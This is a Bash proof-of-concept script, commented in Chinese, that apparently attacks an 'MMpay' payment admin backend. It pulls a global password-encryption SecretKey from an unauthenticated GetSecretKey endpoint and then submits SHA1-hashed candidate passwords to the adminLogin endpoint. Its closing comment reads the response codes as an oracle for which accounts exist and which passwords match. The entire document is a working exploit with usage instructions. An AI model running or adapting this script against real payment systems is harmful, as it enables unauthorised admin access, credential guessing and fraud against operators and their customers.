#!/usr/bin/env bash
# MMpay 支付后台 /v1/login/GetSecretKey 未授权泄露全局口令加密密钥
# 用法: ./mmpay_getsecretkey.sh <API_HOST> [FRONT_HOST] [USERNAME] [PASSWORD_CANDIDATE]
# 例:   ./mmpay_getsecretkey.sh dapi.example.com d.example.com admin 'Admin@123'
set -u
API_HOST="${1:?API_HOST}"; FRONT_HOST="${2:-${API_HOST#dapi.}}"
USER="${3:-admin}"; CAND="${4:-}"
UA='Mozilla/5.0'
UUID="$(uuidgen 2>/dev/null || python3 -c 'import uuid;print(uuid.uuid4())')"

echo '== 0) 前端 config.json 取真实 API 域 =='
curl -sk --noproxy '*' "https://${FRONT_HOST}/config.json" -H "User-Agent: ${UA}"; echo

echo '== 1) 未授权取 SecretKey（主判据）=='
RESP=$(curl -sk --noproxy '*' "https://${API_HOST}/v1/login/GetSecretKey" \
  -H "X-Device-Id: ${UUID}" -H "Origin: https://${FRONT_HOST}" -H "User-Agent: ${UA}")
echo "$RESP"
SK=$(printf '%s' "$RESP" | python3 -c 'import sys,json;print(json.load(sys.stdin).get("data",{}).get("SecretKey",""))' 2>/dev/null)
[ -z "$SK" ] && { echo '[!] 未取到 SecretKey，检查 X-Device-Id / Origin / 是否落到 CDN'; exit 1; }
echo "[+] SecretKey 长度=${#SK}（值已脱敏，脚本内使用）"

echo '== 2) 阴性对照：不带 X-Device-Id =='
curl -sk --noproxy '*' "https://${API_HOST}/v1/login/GetSecretKey" -H "User-Agent: ${UA}"; echo

echo '== 3) adminLogin：SHA1(password + SecretKey) =='
# 若目标实现非裸 SHA1，按前端 bundle 的 enPassword/encrypt 函数替换此处
PW=$(printf '%s%s' "$CAND" "$SK" | sha1sum | awk '{print $1}')
echo "[*] user=${USER} password=${PW}"
curl -sk --noproxy '*' -X POST "https://${API_HOST}/v1/login/adminLogin" \
  -H 'Content-Type: application/json' -H "X-Device-Id: ${UUID}" \
  -H "Origin: https://${FRONT_HOST}" -H "User-Agent: ${UA}" \
  -d "{\"name\":\"${USER}\",\"password\":\"${PW}\"}"; echo
# 判据: 300003=账号存在口令错 / 300015=账号不存在 / code=0=口令命中
